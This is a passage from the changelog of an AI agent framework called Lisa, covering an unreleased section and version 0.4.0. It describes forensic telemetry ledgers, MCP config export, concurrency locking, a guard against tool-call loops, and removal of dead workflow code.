  `turn_forensics` render each turn's approvals grouped by request
  lifecycle and surface other turns' transitions as unattributed
  findings. Tests: `kernel/tests/test_approval_invocation_stamping.py`,
  `runtime/tests/test_approval_ledger.py`,
  `sdk/tests/test_forensics_approvals.py`.

- **Telemetry loss observability — dropped ledger rows are never silent.**
  Every fire-and-forget ledger publish (tool/operation telemetry, token
  usage, off-turn `model.request` rows) now goes through
  `kernel.telemetry.schedule_telemetry_publish`, which logs a WARNING
  naming the source when the publish fails — including the previously
  invisible failure shape: an exception raised *inside* the scheduled
  task was never retrieved and vanished, and the old per-site `try`
  blocks logged at DEBUG at best. Both durable handlers additionally
  stamp each row with a per-instance `sequence` and the writer's
  `ledger_instance` (a restart or a second host process starts a new
  instance at 1), and `ForensicReader` detects sequence gaps within one
  instance, reporting the dropped count as a read note
  (`accounts for N dropped row(s)`) — a lower bound proving rows went
  missing, not which rows. Tests:
  `kernel/tests/test_telemetry_loss_observability.py`.

- **Durable recording of off-turn model calls.** Model calls made by
  operation dispatches outside the turn loop (memory-mining distills,
  consolidation, self-model enrichment) previously left no durable record
  of the exact request they sent — the thread entry's `turn_input.calls`
  covers only the turn loop's own calls, so an off-turn distillation was
  invisible to every forensic read. The `OperationHost` adapter now accepts
  a `CompletionAuditContext` (built by the operation registry from the
  dispatch's own context, the single choke point every dispatch flows
  through): each gateway completion archives the verbatim request as an
  `r<sha256>` result object via the same `persist_request` seam the turn
  loop uses, appends a `model.request` row to `decisions.jsonl`
  (`operation_id`, `request_ref`, `turn_index` — `null` when the dispatch
  belongs to no turn — `user_slug`, `thread_store_slug`), and publishes its
  token usage on `lisa.token_usage` with `call_site: "operation"` so
  off-turn spend is attributable for the first time. Recording and
  telemetry are strictly best-effort: neither can fail the completion.
  Hosts that stamp no `request_recorder` keep the previous unrecorded
  behavior. Tests: `kernel/tests/test_operation_request_audit.py`.

- **MCP client-config export — Lisa's servers usable without the turn loop.**
  `/mcp export` renders the runtime's compiled MCP servers as an `mcpServers`
  document another agent client (Claude Desktop, VS Code, Cursor, another
  harness) can paste, plus the warnings, omissions, and per-entry shell
  invocation. The pure projection lives in
  `sdk.mcp_host.export.export_mcp_servers`; `runtime.mcp_export`
  supplies the resolved data dir and the console-script path for
  in-process configs. The export never starts the pool, so it works before
  startup and after shutdown. Flags: `--server <id>` (repeatable),
  `--include-http`, `--include-internal`. Three properties are enforced and
  tested: only an allowlist of behavioral env vars is exported (credential
  values become `${NAME}` placeholders, and inherited `PATH`/`HOME`/tokens
  never appear); servers whose host tool policy hides all their tools
  (`lisa-content`) are omitted by default because exporting them would expose
  a surface the host never exposed; and a restrictive `tool_policy` is
  reported as widened rather than presented as equivalent. Unrepresentable
  servers (in-process without an installed console script, download-only
  binaries, HTTP endpoints without a resolved URL) are reported with a reason
  instead of dropped.
- **Docs:** [MCP interoperability](docs/MCP_INTEROP.md) covers the deployment
  scenario, which servers to expose, the identity-is-a-host-responsibility
  limit, and the export contract.
- **Tests:** `sdk/tests/test_mcp_host_export.py`,
  `runtime/tests/test_mcp_export.py`, and the `/mcp export` cases in
  `runtime/tests/test_commands_mcp.py`.

- **Concurrent multi-process executions.** Overlapping turns on one data dir
  no longer collide on the thread store. A new `sdk.filelock` module provides
  cross-process advisory locking (`file_lock` / `async_file_lock`), atomic
  temp-file replacement (`atomic_write_text` / `atomic_write_bytes`), and
  owner-PID liveness checks (`is_process_alive`). The thread store, the
  approval store, the code-artifact store, the installed-packs lock, and the
  intake state file all serialize on a sidecar `.lock` and write atomically.
  Pack installs and activation updates serialize on `.packs-venv.lock`.
- **Isolated conversations.** `conversation_id` (or `LISA_CONVERSATION_ID`)
  isolates a conversation's thread store under
  `<thread_dir>/<user_slug>--<conversation_id>` and scopes `surface_id` for
  approvals, recovery items, and work products, while packs, policy, and
  models stay shared under `data_dir`.
- **Tests:** `runtime/tests/test_concurrent_executions.py`.

### Changed

- **Linear history: rebase and squash, never merge commits.** `main` receives
  changes only by rebase (fast-forward) or squash merge. Repository protection
  enables required linear history and disables merge commits, so GitHub rejects
  a merge at the server; the release checklist records those settings and no
  workflow check duplicates them. The release sequence now rebases the release
  branch instead of merging `main` into it. `.github/instructions/commit-workflow.md`
  states the rule for agents: integrate with `git rebase origin/main`, fold
  corrections with `fixup!` plus `--autosquash`, and never merge or force-push
  `main`.
- **Docs:** [Release checklist](docs/RELEASE_CHECKLIST.md#pr-based-releases-and-protected-main),
  [contributing](CONTRIBUTING.md#commit-conventions), and the README publishing
  section describe the linear-history policy.

- **Changed-line coverage is aggregated across CI platforms.** Each
  OS/Python job still enforces the package coverage floors; the 95% changed
  source threshold runs on the combined matrix data so platform-specific
  branches are measured where they can execute.

- **`lisa-memory --readonly` is now enforced.** The flag was declared but
  ignored, so writes succeeded on a read-only server. `SqliteMemoryStore`
  gains `readonly=True`, which opens the database with SQLite `mode=ro`,
  creates no file when the database is absent, refuses to migrate a stale
  schema, and raises `ReadOnlyMemoryStoreError` from `record_memory`,
  `delete_memory`, `retire_memory`, and `update_salience`. The three mutating
  MCP tools translate that into a tool error. Recall keeps working: its
  access-tracking update is skipped rather than turning a read into a failure.
- **Tests:** `sdk/src/sdk/memory/tests/test_store.py`,
  `mcp_server/tests/test_mcp_servers.py`.

- **Overlapping turns get distinct turn indices.** A turn's index is now
  reserved at start from `<base>.reservations.json`
  (`max(committed entries, highest live reservation + 1)`) and released at
  commit — atomically, under the same store lock — or on any other exit path.
  Two concurrent turns previously both claimed the same index. The committed
  index remains the log position, so the log stays contiguous; when a turn
  commits under a different number the entry records `provisional_turn`, and
  the forensic reader joins telemetry through it. Reservations owned by dead
  processes are pruned on read, so a crashed turn's index is reusable.
- **The zstd thread dictionary is no longer retrained in place.** Once
  `<base>.dict.zstd` exists it is never overwritten, so segments compressed
  with it stay decompressable for the lifetime of the thread.
- **Tests:** `runtime/tests/test_thread.py`,
  `sdk/src/sdk/forensics/tests/test_join_render.py`.

### Fixed

- **Windows thread-store hash chains handle CRLF line endings.** CRLF
  terminators are excluded from entry and seal hashes, matching the
  newline-independent line identity used by the verifier.
- **Concurrent token-usage writers retain distinct event identities.**
  Generated idempotency keys now include the handler instance and sequence,
  so simultaneous writers cannot collide when the system clock has coarse
  resolution.
- **Packs-venv seeding no longer breaks on Windows drive-letter URLs.** A
  `--source local` install on Windows records each framework package's PEP 610
  `direct_url.json` as a drive-letter URL (`file:///C:/Code/lisa/kernel`).
  First-boot seeding of the packs venv decoded that record textually
  (`removeprefix("file://")`), producing `/C:/Code/lisa/kernel` — a malformed
  path `uv pip install` rejects with *"path could not be converted to a
  URL"*. Every required-pack auto-install then failed
  (`Install failed for 'git+…lisa-pack-serper@main'` / `Failed to seed packs
  venv with framework packages`), surfacing as the startup error panel on
  both installer steps that launch `lisa`. The decode now strips the stray
  leading slash from drive-letter paths (uv accepts forward slashes) and
  percent-decodes via `urlparse`; `file://` URLs with a non-`localhost`
  host (UNC shares) are skipped rather than producing an unshippable
  requirement. POSIX shapes (`file:///opt/lisa/kernel`) are unchanged.
  Tests: `runtime/tests/test_paths_framework_root.py`.

- **Forensics reads the conversation-scoped thread store.** A host that
  isolates one thread store per conversation names the store
  `<user_slug>--<conversation_id>`, but `/forensics` resolved the store from
  `config.user_slug` alone. The operator's view therefore read a different
  (usually empty) store than the one the turn wrote, and the model's
  `turn_forensics` operation read the same wrong store — so the two views
  diverged exactly where they are supposed to agree. `ForensicReader` now
  takes a `thread_store_slug` separate from `user_slug`: the store stem
  selects the thread, while `user_slug` still scopes the shared ledgers,
  whose rows are stamped with the plain user slug. The two must not be
  conflated — scoping the ledgers by the store stem would silently join no
  evidence at all, with no note to say so. The store stem rides on the
  operation context (`OperationExecutionContext.thread_store_slug`,
  `TurnIdentity.thread_store_slug`) so the pack layer reads the store the
  host wrote without guessing it.
- **Tests:** `runtime/tests/test_forensics_command.py`,
  `sdk/packs/introspect/tests/test_turn_forensics.py`.
- **Forensics keeps one conversation's telemetry off another's turns.** Turn
  indices are per-thread, so two conversations of one user both count from
  zero and their ledger rows collide on the same index. Scoping the shared
  ledgers by owner alone therefore presented one conversation's decisions and
  dispatches as another's — which is worse than an empty thread, because it
  looks correct. `turn.decision` and `tool.telemetry` rows now carry the
  thread's store stem, and `sdk.forensics.filter_owned` scopes by it beside
  the owner. The stem is the same value that names the thread store, so the
  store and the rows that join onto it are scoped by one identifier.
  The stem rides on every writer: `turn.decision`, `tool.telemetry` (tool and
  operation dispatch), and the token-usage cost rows, so a turn's decisions,
  its dispatches, and its cost are all attributable to one thread. The host's
  resolved thread directory rides on the operation context too, so the model
  view reads the directory the host writes to rather than re-deriving one
  from the environment (a `--thread-dir` argument was invisible to it).
  **Migration:** ledger rows written before this change carry no stem and are
  excluded from a scoped read, so pre-upgrade turns show no dispatch or
  decision evidence (the bundle states the count). A turn paused before this
  change still resumes: the stem is not part of a turn's identity, so it does
  not affect the resume guard.
- **Identical tool-call batches no longer loop.** The model could re-issue
  the exact same tool-call batch (same tools, same arguments) until the turn
  was killed — the 2026-10-28 researcher loop repeated one
  `thread_read_recent` + `thread_search` pair 33 times. The new
  `max_identical_tool_batch_repeats` setting (default 3) refuses the next
  repeat with tool messages telling the model to answer from the results it
  already holds, and one further repeat forces a no-tools final synthesis.
  The signature is the sorted (name, sorted-key arguments) pairs, so call
  ids, argument key order, and spacing cannot hide a repeat; kernel-
  synthesized batches never count, and `0` disables the guard.
- **Tests:** `kernel/tests/test_repeated_tool_batch_guard.py`.

- **Abandoned workflow plans retire instead of decorating every later turn.**
  A plan's steps could only be completed by a write-receipt match, so a read
  step never completed and an abandoned plan kept re-attaching its progress
  footer and in-flight handoff to every later turn, re-routing unrelated
  work. A plan now retires after `workflow_plan_idle_turn_limit` (default 2)
  consecutive *idle* turns — turns that neither complete a step nor run in
  any open step's mode. Completion evidence is rebuilt as per-unit
  `(kind, mode_id, capability_id)` units: write receipts for write steps,
  and for read steps the step's mode handing off, recorded per entry in the
  new `departed_modes` field so multi-hop turns (planner → thinker →
  researcher) credit every departed mode rather than only the last
  `handoff_to` hop.
- **Tests:** `kernel/tests/test_workflow_view.py`.

### Removed

- **Automatic memory backup on server boot.** `lisa-memory` dumped `memory.db`
  to `<data_dir>/data/backups/` and pruned old dumps every time it started —
  a write on a read path, and repeated churn for a client that spawns the
  server per call. The whole feature is gone: `sdk.memory.backup`, the
  `--backup-keep` flag, `LISA_MEMORY_BACKUP_KEEP`, `DEFAULT_KEEP_BACKUPS`, its
  tests, and its direct-I/O allowlist entry. Point-in-time copies belong to
  the deployment's own SQLite-aware backup process; `docs/STORAGE.md` now says
  so.
- **BREAKING for SDK consumers: `sdk.memory`'s public surface changed.**
  `sdk.memory` previously re-exported only `DEFAULT_KEEP_BACKUPS` and
  `backup_memory_db`; it now exports the store's real public API —
  `SqliteMemoryStore`, `ReadOnlyMemoryStoreError`, `EmbeddingProvider`,
  `SCHEMA_VERSION`, and `DEFAULT_TTL_DAYS`. The two removed names are gone
  with the backup feature, so a consumer importing them from `sdk.memory`
  must move to its own backup process.

## [0.4.0] - 2026-10-28

### Added

- **PR-based release preparation and a required merge gate.** CI now runs for
  every PR and main push, including documentation-only changes. The single
  fail-closed `Merge gate` checks quality, documentation, and the full test
  matrix. The release checklist describes protected-main settings and release
  PRs; publishing rejects tags whose commits are not on main. Manual workflow
  dispatch is validation-only even when targeting an existing version tag.

- **Conditional operation blocks in mode instruction markup.** Mode authors
  can wrap procedural instruction text in
  `<!-- if operation:<id> -->` ... `<!-- endif -->`; the kernel evaluates the
  block once at mode-load time against the installed operation catalog
  (new pure module `kernel.instruction_conditionals`). Blocks for
  uninstalled operations are removed before the body is stored, so prose
  naming a missing operation never reaches the model's prompt; kept blocks
  lose only their marker lines. Markers inside fenced code blocks are
  literal text (fence tracking follows CommonMark: same character, at least
  as long), the transform is idempotent, and malformed markers drop only the
  marker line so the authoring error stays visible. The pre-strip body is
  retained as `WorkflowModeConfig.instruction_body_raw`, and the
  operation-binding warning is downgraded to debug when the only reference
  was inside a stripped conditional block. Applied at both load paths: the
  disk loader (`_load_mode_from_dir`) and the MCP catalog path
  (`_ensure_catalog_loaded`).
- **Tests:** `kernel/tests/test_instruction_conditionals.py`

- **Lossless size-segmentation for `decisions.jsonl`.** `DecisionTelemetryHandler`
  now seals the active file to `decisions.jsonl.<n>` once it reaches
  `segment_max_bytes` (default 8 MiB), mirroring the thread store's seal
  semantics: sealed segments are never deleted, so forensic evidence is
  preserved. `RotatingFileHandler` is deliberately not used because it deletes
  the oldest backup. The forensic reader now passes `backup_count=None` for
  `decisions_path`, so the full segment set is read. `read_jsonl_tail` /
  `rotated_segments` gain a `backup_count=None` mode that discovers every
  numbered segment.
- **Tests:** `kernel/tests/test_decision_telemetry.py`,
  `sdk/src/sdk/forensics/tests/test_logrec.py`

- **Ambient behavioural signals — Lisa notices repeating failure instead of
  waiting to be asked.** The post-turn slice now runs
  `compute_behavioral_signals` over a short window of recent turns and injects
  a context item *only when a pattern crosses its threshold*: a blocked streak,
  a dispatch failure rate, concentrated failures in one turn, a turn that
  dispatched work but recorded no effect receipts, mode dwell, or a cost spike
  against the window median. Three properties matter. It is **gated
  independently of `operational_health`** — health answers "is the host
  degraded?", and a streak of blocked turns on a healthy process is precisely
  the case that gate would hide. It is **silent by default**, so an ordinary
  turn still costs zero prompt tokens. And it is **bounded for the slice
  budget**: 12 turns and 256 KiB per telemetry file, measured at 21–34 ms on a
  live store where a thread entry averages ~128 KiB. A 40-turn window cost
  ~50 ms on its own, which is why the ambient scan stays narrow and the wide
  view lives in `/forensics`.
- **Tests:** `sdk/src/sdk/forensics/tests/test_signals.py`,
  `runtime/tests/test_behavioural_signals_slice.py`

- **`turn_forensics` — the model can examine its own recorded turns.**
  `sdk/packs/introspect` gains an ambient, read-effect operation that reads the
  evidence for one or more past turns: the thread entry, the lifecycle
  decisions that drove it, every dispatch that ran, and what it cost, joined on
  `turn_index`. It is a runtime operation (`turn_forensics.yml` + `.py`) whose
  handler is thin — `sdk.forensics` does the reading and
  `sdk.forensics.render_bundle` does the formatting — so the model's view and
  the operator's `/forensics` view cannot diverge. Parameters are deliberately
  narrow: `turns` (`last` / `N` / `N-M`), `focus` (emphasis only — every focus
  returns the full evidence, so asking a narrow question cannot hide the
  finding), `max_records` (clamped), and `include_raw` (off by default; it
  bypasses read-time redaction for that call and says so in the bundle).
  Scope comes from the execution context, never from a parameter, so a caller
  cannot name another user's evidence.
- **`reflect_self` removed.** It was unreachable — no mode bound it, it had no
  `mode_allowlist` and no `default_available`, so the registry never advertised
  it — while reading as though self-reflection existed. Removed along with its
  response model, test module, vulture exemption, and the now-unused
  `LisaReflectionArtifact` / `ReflectionHealth` kernel contracts.
- **One redaction contract.** `sdk.thread.resolve_redaction_policy` now owns the
  `LISA_THREAD_REDACTION_*` contract; the `lisa-thread` server and the forensic
  reader both delegate to it instead of each carrying a copy. Two readers
  disagreeing about whether a deployment redacts is a privacy bug, not a
  cosmetic one.
- **Tests:** `sdk/packs/introspect/tests/`

- **`sdk.forensics` — one forensic reader for the host and the pack layer.**
  The rotation-aware JSONL reader, timestamp parsing, and window filtering added
  with the introspection fix lived in `runtime.introspect`, but the introspect
  pack may not import `runtime`. They now live in
  [`sdk/forensics`](../sdk/src/sdk/forensics/), and `runtime.introspect` is a
  thin caller — one parser, two consumers, instead of the two independent log
  parsers that previously drifted far enough apart for one to read a field the
  other never wrote. `ForensicReader` joins the thread store with the decision,
  dispatch, and token-usage logs on `turn_index`; unmatched records are surfaced
  as `unattributed` rather than dropped, and a missing source appears in
  `sources.missing` rather than as a clean empty section. Reads are bounded by
  turns, records, and bytes, and every bound that fires appends a note.
  `render_bundle` is the single formatter, collapsing repeated receipts and
  repeated log messages into counted entries so a busy turn stays a summary.
  Thread text is redacted at read time, matching the `lisa-thread` server's
  own projection contract.
- **Tests:** `sdk/src/sdk/forensics/tests/`

- **Introspection reads the real 24h window, and the real `msg` field.** The
  self-model's token summary claimed a 24h window while summing a fixed tail of
  200 lines, and its log-error list read `message` — the key the *retired*
  bespoke writer used — so every error carried an empty message (576 of 576 rows
  in a live log). Both summaries now stream the rotation set
  (`logs/runtime.jsonl.1`..`.3`) under a byte budget and filter on the record's
  own timestamp, so an error or a spend is attributed to the window it actually
  falls in. Health classification deliberately keeps a **15-minute** window:
  its thresholds were calibrated against a 100-line tail, and feeding them a 24h
  count reclassifies nearly every session as `critical` — which, because the
  self-model injects its vibe only when health is degraded or struggling, would
  turn an ambient per-turn signal into permanent prompt overhead.
- **Tests:** `runtime/tests/test_introspect.py`

- **Durable decision and dispatch telemetry (`decisions.jsonl`).** The turn loop
  already published `turn.decision` (per-iteration lifecycle action, reason,
  in-stage counter, receipt counts) and `tool.telemetry` (per-dispatch target,
  status, duration, error) on the event bus — but nothing durable subscribed, so
  both were dropped and the only persisted telemetry was token usage. That made
  post-hoc "why did this turn behave that way?" unanswerable from logs: the
  record existed only as rate-limited prose. `DecisionTelemetryHandler` now
  appends both topics to `<data-dir>/logs/decisions.jsonl`, one JSON line per
  record tagged with its `topic`. It writes directly rather than through stdlib
  logging, because the root file handler's `RateLimitFilter` suppresses repeated
  identical records — exactly the shape of a mode resolving the same lifecycle
  action on consecutive iterations. A dedicated file also segments independently,
  sealing the active file to ``decisions.jsonl.<n>`` once it reaches the size
  threshold; sealed segments are never deleted, so verbose runtime logging
  cannot evict the ledger.
- **`turn_index` — one join key across thread, decisions, dispatches, and cost.**
  `TurnIdentity`, `ToolExecutionContext`, `OperationExecutionContext`,
  `TokenUsageEvent`, and `ToolExecutionTelemetry` now carry the global thread
  turn index, propagated from the value `handle_message` computes at turn start.
  Per-turn cost was previously unattributable: `TokenUsageEvent` named a `mode_id`
  but no turn, so a model call could only be billed to a mode, never to the turn
  that caused it. The index is threaded through `_build_minimal_context`,
  `_to_tool_context`, the fork/declarative/FSM context copies, and the
  `turn.decision` / `tool.telemetry` / `token_usage` publish sites, so a decision
  row, a dispatch row, a token row, and a thread entry for the same turn address
  each other. A `None` index means "not attributable to a turn" (off-turn slice
  work, a thread-less host) and is deliberately distinct from `0`, the first
  real turn; `resolve_turn_index` normalizes raw values.
- **Tests:** `kernel/tests/test_decision_telemetry.py`,
  `runtime/tests/test_turn_index_propagation.py`

- **`/workflow` — inspect and conclude the active multi-step workflow.** A
  plan written by the `planner` mode (`## Plan`) is injected into every later
  turn's briefing and steers handoffs toward its declared steps. It previously
  had only two endings: finish every step, or supersede it with a new plan. An
  abandoned plan therefore stayed active forever — costing context on every
  turn and misdirecting routing. `/workflow` (or `/workflow status`) renders the
  steps and the current one; `/workflow conclude [reason]` appends a thread
  entry carrying `provenance.workflow_conclusion`, and
  `derive_workflow_view` stops deriving at that marker. Because the marker is
  thread data rather than in-process state, the decision survives restarts and
  the operator's reason stays auditable. A conclusion only retires plans that
  precede it, so an older conclusion cannot kill a newer plan. `/plan` was not
  usable as the verb: it is the planner mode's own `command_pattern`, and host
  commands dispatch first.
- **Tests:** `runtime/tests/test_workflow_command.py`

- **`storage.edit_file` — an exact-edit primitive for the file sandbox.**
  Changing one line previously meant `read_file` → rewrite → `write_file`,
  which requires the caller to reproduce every byte it did not intend to
  touch. For an artifact whose value *is* its evidence — a tracker entry, a
  ledger row — reconstructing the document from memory is precisely the
  wrong operation, so the honest move was to not make the edit at all. The
  new tool replaces one exact substring in place:

  - the match is byte-exact (indentation and line endings included), and a
    zero-match failure names a CRLF/LF mismatch explicitly instead of
    reporting a bare "not found";
  - an ambiguous match is refused with the candidate line numbers rather
    than resolved by guessing, unless `replace_all` is set;
  - `expected_sha256` binds the edit to a revision, and `stat_file` now
    reports `sha256` (empty for directories) so the guard has a source of
    truth;
  - the new bytes are staged beside the target and swapped in with
    `os.replace`, preserving the file mode, so an interrupted edit leaves
    the original intact rather than truncated.

  Published as `storage.edit_file`, ambient-available by default like
  `write_file` and `append_file`. It is part of the canonical `storage`
  capability contract, so an out-of-tree implementation (e.g. the Go
  Connector SDK port) must add it before it can be selected — see the
  [connector contract](docs/GO_CONNECTOR_SDK.md).
- **Tests:** `sdk/src/sdk/storage/tests/test_backend.py`,
  `mcp_server/tests/test_storage_server.py`

### Changed

- **`fetch_page` routes through the `fetch` MCP capability.**
  `providers.capabilities.fetch` was silently ignored because `fetch_page`
  fetched in-process, so selecting `lisa-fetch-go` never launched (or
  downloaded) the Go binary. A built-in `lisa-fetch` capability server
  (`fetch_url`, `invalidate_fetch_cache`) is now the default owner, and tools
  reach it through the new `ToolExecutionContext.mcp_tool_call` seam, bound on
  every dispatch path; `fetch_page` fails loudly without it. The Python fetch
  server raises `ToolError` so the HTTP status reaches the caller.
  **Migration:**
  - `FETCH_PAGE_TIMEOUT_SECONDS` is removed; the selected fetch server owns
    the timeout.
  - `fetch_page` no longer revalidates with ETags.
  - A `providers.capabilities` selection that no loaded manifest claims is now
    a startup error instead of being ignored (`sandbox` is exempt). Fix the
    capability name or install the pack that provides it.
  - Custom hosts and test doubles that build `ToolExecutionContext` for
    `fetch_page` must supply `mcp_tool_call` (packstest's
    `ToolContextFactory` accepts a double).
- **`lisa-pack-search` retired; its two capabilities moved to their real
  owners.** The pack's `web_search` *contract* stub now ships in
  `lisa-pack-core` (`sdk.packs.core.tools.web_search`), next to `fetch_page`,
  so `tool_ids: [web_search]` stays resolvable in a session with no provider
  pack installed — the kernel validates declared tool ids and would otherwise
  raise at catalog build. `discussion_briefing` now ships in
  `lisa-pack-personas` (`lisa_packs.personas.operations.research`), the same
  pack as `thinker`, its only consumer, and no longer relies on cross-pack
  export. `providers.tools.web_search` is still required whenever more than
  one of core/Tavily/Brave/Serper is active: they all still declare
  `tool_id: web_search`.

### Removed

- **Dead whole-file `read_recent` readers deleted.**
  `DecisionTelemetryHandler.read_recent` and
  `TokenUsageTelemetryHandler.read_recent` had no production caller —
  only their own tests invoked them — while performing an unbounded
  `read_text().splitlines()` whole-file read that contradicts the
  byte-bounded reader discipline the forensic path established, and the
  decisions variant was silently lossy against the segmented format
  (it read only the active file, ignoring sealed segments). Tests that
  used `read_recent` as an oracle for append/filter/sequence behavior
  now read the JSONL file directly, matching sibling tests. No behavior
  change: no production caller existed.
- **The staged-workflow FSM deleted.** Modes could declare `mode_kind:
  workflow` and ship one `{stage_id}.md` file per stage, forming an
  intra-mode finite state machine with `start_stage_id`,
  `allowed_next_stages`, and `terminal` edges. It never carried real work:
  no installed pack (repo, `lisa-pack-*`, `lisa-packs`, `lisa-packs-wip`,
  `packs-wip`) shipped stage files; 19 of 20 modes declaring
  `start_stage_id` declared `none`; and across 1,043 real turns the thread
  recorded 13 `transitioned_to` events, all mode-level re-entries rather than
  stage advances. Deleted end to end:
  - **Contracts:** `WorkflowStageConfig`, `WorkflowModeConfig.start_stage_id`
    / `.stages`, `WorkflowPosition.stage_id`, `ForkTarget.stage_id`,
    `DelegationSpec.stage_id`, and the `workflow` member of `ModeKind`
    (now `chat | action`).
  - **Loader/validation:** the per-mode stage scan and parser, the
    stage-graph invariants, `synthesize_stage_graph` (which fabricated a
    one-stage graph for every stageless mode), `load_stage_instruction_markdown`,
    and `is_terminal_stage`.
  - **Turn loop:** the intra-mode stage branch of `transition_stage`, the
    stage-instruction injection into the system prompt, and the
    terminal-stage closing-summary pass. `transition_stage` now resolves a
    mode handoff (or `fork:`) only.
  - **Catalog + SDK:** stage serialization/deserialization on both the
    kernel MCP catalog and `sdk.content` (they were independent
    implementations of the same contract), plus stage emission from
    `build_mode_catalog_json`.

  `ModeKind` rejecting `workflow` is deliberate: a stale pack that still
  declares it now fails at load with a message naming the removal instead of
  silently loading a shape the kernel no longer honors.
  `WorkflowPosition.origin="adhoc"`, `transitioned_to`, and
  `RecoveryRecord.stage_id` remain as read-only legacy fields so persisted
  threads and recovery records still load; nothing writes them.
- **Ad-hoc workflow compilation deleted.** The kernel could derive a step
  chain from routing intents when a multi-step request did not use the
  planner. It could not run: it required a host-supplied
  `workflow_position_updater` (the shipped host wires `None` — it derives the
  view from the thread) *and* the absence of `planner` from the catalog
  (`planner` ships in the always-on `lisa-pack-core`). A workflow now
  originates only from a `## Plan` block. Removed with it:
  `compile_steps_from_routing_targets` and its private ordering helpers, the
  dead branch in `_advance_handoff_workflow_position`, and
  `_receipts_for_mode` (never called).
- **`web_research` operation deleted.** It had zero executions across 1,023
  logged turns; research work ran through the `web_search` *tool* directly,
  and its only other appearances were a documentation example and repeated
  startup import warnings (`No module named 'lisa_packs'`). No mode declared
  it in `allowed_operation_ids` or any lifecycle slot, so nothing resolves
  it.

### Fixed

- **Pack binary servers resolve the release you installed.** A
  `git+...@vX.Y.Z` pack install now takes its binary release tag from the
  PEP 610 `direct_url.json` `requested_revision`, not the built distribution
  version, which hatch-vcs can derive as a post/dev version from uv's cached
  git tags after a tag moves. That stale version made every pack binary server
  get skipped, and an explicit `providers.capabilities` selection then failed
  with an unexplained "does not match any declared implementation". Binary
  servers without a resolvable release are now excluded before capability
  selection (explicit `binary_download.version` and local binaries are
  unaffected), a selection error naming a skipped server includes the skip
  reason, and uncaught CLI tracebacks are printed to stderr alongside the
  structured log. **Migration:** a host that previously limped along with a
  skipped binary server now starts without it, and explicitly selecting it is
  an error until a release resolves.
- **Forensics no longer leaks another user's telemetry on a shared root:** the
  decision, dispatch, and token ledgers under `<data-dir>/logs` are shared by
  every user, and `turn_index` is per-thread, so a scoped `/forensics` or
  `turn_forensics` read joined another user's dispatches, spend, and model
  names onto the requester's colliding turns, and the behavioural-signals
  slice counted them. `turn.decision` and `tool.telemetry` payloads
  (`ToolExecutionTelemetry.user_slug`) now carry the owner; `ForensicReader`
  and `compute_behavioral_signals(user_slug=...)` keep only that user's
  records via `sdk.forensics.filter_owned`. **Migration:** ledger records
  written before this change have no owner and are excluded from scoped reads
  (the bundle reports the count), so pre-upgrade turns show no dispatch or
  decision evidence.
- **Tests:** `sdk/src/sdk/forensics/tests/test_reader.py`,
  `sdk/src/sdk/forensics/tests/test_signals.py`,
  `runtime/tests/test_turn_index_propagation.py`
- **Forensic reads cover the requested turns, within bounds:** the forensic
  reader parsed the whole thread before applying the turn cap, read only the
  newest 8 MiB of each ledger (so dispatches and costs for older turns
  silently vanished behind newer traffic), and emitted every unattributed
  record in the bundle. The cap is now applied before the thread read; ledgers
  are read backwards from the newest segment and stop at the requested turns'
  time floor; records naming a requested turn are always kept while
  unattributed ones are capped to the newest `max_records` with a note; and a
  read that exhausts its byte budget before covering its span reports a
  lower-bound note. `iter_jsonl_tail` is replaced by `read_jsonl_tail`, which
  returns `JsonlTail(records, truncated)`, and the default budget rises from
  8 MiB to 32 MiB so it covers a full runtime log rotation set.
- **Partial telemetry is labelled in introspection:** the 24h token and
  log-error summaries read with the same windowed reader. `TokenUsageSummary`
  gains `partial`, and `IntrospectSnapshot` / `LisaSelfModelArtifact` gain
  `log_errors_in_window` (the total before the 50-entry evidence cap) and
  `log_errors_partial`; the self-model vibe names any summary that is a lower
  bound.
- **Tests:** `sdk/src/sdk/forensics/tests/test_logrec.py`,
  `sdk/src/sdk/forensics/tests/test_reader.py`,
  `runtime/tests/test_introspect.py`, `sdk/tests/test_self_model_telemetry.py`
- **Self-model context item retracted on recovery:** the self-model slice
  published `state:self_model:<user>` while degraded but returned early on a
  healthy, empty or failed run without removing it, so a recovered runtime kept
  injecting the stale degradation. Every non-degraded outcome now retracts it.
- **Tests:** `runtime/tests/test_self_model_slice.py`
- **A cleared behavioural pattern no longer lingers in the prompt.** The
  signals slice replaced its context item when a pattern fired but returned
  early on a nominal window or a failed scan, so the previous turn's
  "consecutive turns ended blocked" warning stayed in `context_items` after
  the streak ended. Both paths now retract the item.
- **Tests:** `runtime/tests/test_behavioural_signals_slice.py`
- **Forensics reads sealed `decisions.jsonl` segments newest-last, and
  behavioural signals stay inside their turn window.** Append-only sealed
  segments (`.1` oldest) were ordered like `RotatingFileHandler` backups
  (`.1` newest), so a byte budget kept the *oldest* sealed segment and dropped
  newer evidence. The slice-time signal scan also read only `.1`–`.3` and
  counted dispatches and token cost from turns outside the twelve examined,
  so failures and spikes from old turns surfaced as current patterns. Sealed
  segments are now discovered ascending, signals read the full sealed set,
  and ledger and cost rows are scoped to the examined turns.
- **Tests:** `sdk/src/sdk/forensics/tests/test_logrec.py`,
  `sdk/src/sdk/forensics/tests/test_signals.py`
- **A write step completes only when one receipt carries both its mode and its
  capability.** Per-receipt mode stamping matched the step's mode and
  capability against independent sets, so a multi-mode turn with
  `writer/save_notes` and `other/save_report` receipts falsely completed a
  `writer/save_report` step. Completion now matches `(mode, capability)`
  pairs from the same receipt, keeping the entry-mode fallback for legacy
  receipts.
- **Tests:** `kernel/tests/test_workflow_view.py`
- **MCP tools with a missing or empty input schema now warn instead of silently
  degrading to "takes no parameters".** Three sites in
  `kernel.tools.mcp_client` fell back to `{"type": "object", "properties": {}}`
  without a diagnostic: the synthetic-tool rebuild
  (`_reindex_synthetic_tools`), the lenient raw-POST `tools/list` retry
  (`_list_tools_lenient`), and the server tool-spec build
  (`_build_server_tool_specs`). A schema-losing MCP server therefore presented
  as a model-side failure — the tool was advertised but its parameters were
  invisible, so the model could not call it correctly and nothing in the log
  said why. Each site now emits a warning naming the server and tool and
  stating the consequence. The fallback value itself is unchanged; only the
  silence is fixed.
- **A mode can no longer hand off to itself via the `default` carve-out.** The
  mode-handoff gate in `_execute_mode_handoff` read
  `if target_stage not in routing_targets and target_stage != "default":`. The
  exemption was redundant for every ordinary target: `default` is routable, so
  it is already listed in every other mode's routing targets, and a mode never
  lists itself. Its only real effect was to accept `default` -> `default`, a
  self-transition the general rule rejects, silently re-entering the mode that
  issued the call (observed directly: a `default` -> `default` transition
  returned `handoff_to == "default"`). The clause is gone; the
